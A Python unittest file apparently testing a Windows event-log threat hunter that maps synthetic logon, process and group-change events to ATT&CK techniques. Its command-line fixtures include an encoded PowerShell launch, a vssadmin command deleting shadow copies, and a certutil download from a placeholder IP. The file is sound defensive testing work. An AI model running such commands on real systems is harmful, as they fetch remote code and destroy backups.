import unittest

import windows_event_hunter as w


def ev(event_id, minute=0, **fields):
    return {"time": f"2026-12-28T10:{minute:02d}:00+03:00", "event_id": event_id, "computer": "PC1", **fields}


def logon(event_id, minute, user):
    return ev(event_id, minute, TargetUserName=user, IpAddress="203.0.113.5")


class Tests(unittest.TestCase):
    def techniques(self, *events):
        return [a["technique"] for a in w.hunt(events)]

    def test_commands(self):
        for command, technique in [("powershell.exe -nop -enc " + "QUJD" * 8, "T1059.001"),
                                   ("vssadmin delete shadows /all /quiet", "T1490"),
                                   ("certutil -urlcache -f http://203.0.113.5/a a", "T1105")]:
            self.assertEqual(self.techniques(ev(4688, CommandLine=command)), [technique])
        self.assertEqual(self.techniques(ev(4688, CommandLine="powershell.exe -ExecutionPolicy Bypass -File backup.ps1")), [])

    def test_office_child(self):
        e = ev(4688, ParentProcessName=r"C:\Office\WINWORD.EXE", NewProcessName=r"C:\Windows\System32\cmd.exe")
        self.assertEqual(self.techniques(e), ["T1204.002"])

    def test_spray_then_success(self):
        events = [logon(4625, i, f"user{i}") for i in range(5)] + [logon(4624, 6, "user3")]
        self.assertEqual(self.techniques(*events), ["T1110.003", "T1078"])

    def test_brute_force(self):
        self.assertEqual(self.techniques(*[logon(4625, 1, "admin") for _ in range(12)]), ["T1110.001"])

    def test_normal_logons(self):
        self.assertEqual(self.techniques(logon(4625, 0, "ann"), logon(4625, 1, "ann"), logon(4624, 2, "ann")), [])

    def test_admin_group(self):
        self.assertEqual(self.techniques(ev(4732, TargetUserName="Administrators", MemberName="bob")), ["T1098"])
        self.assertEqual(self.techniques(ev(4732, TargetUserName="Printers", MemberName="bob")), [])


if __name__ == "__main__":
    unittest.main()
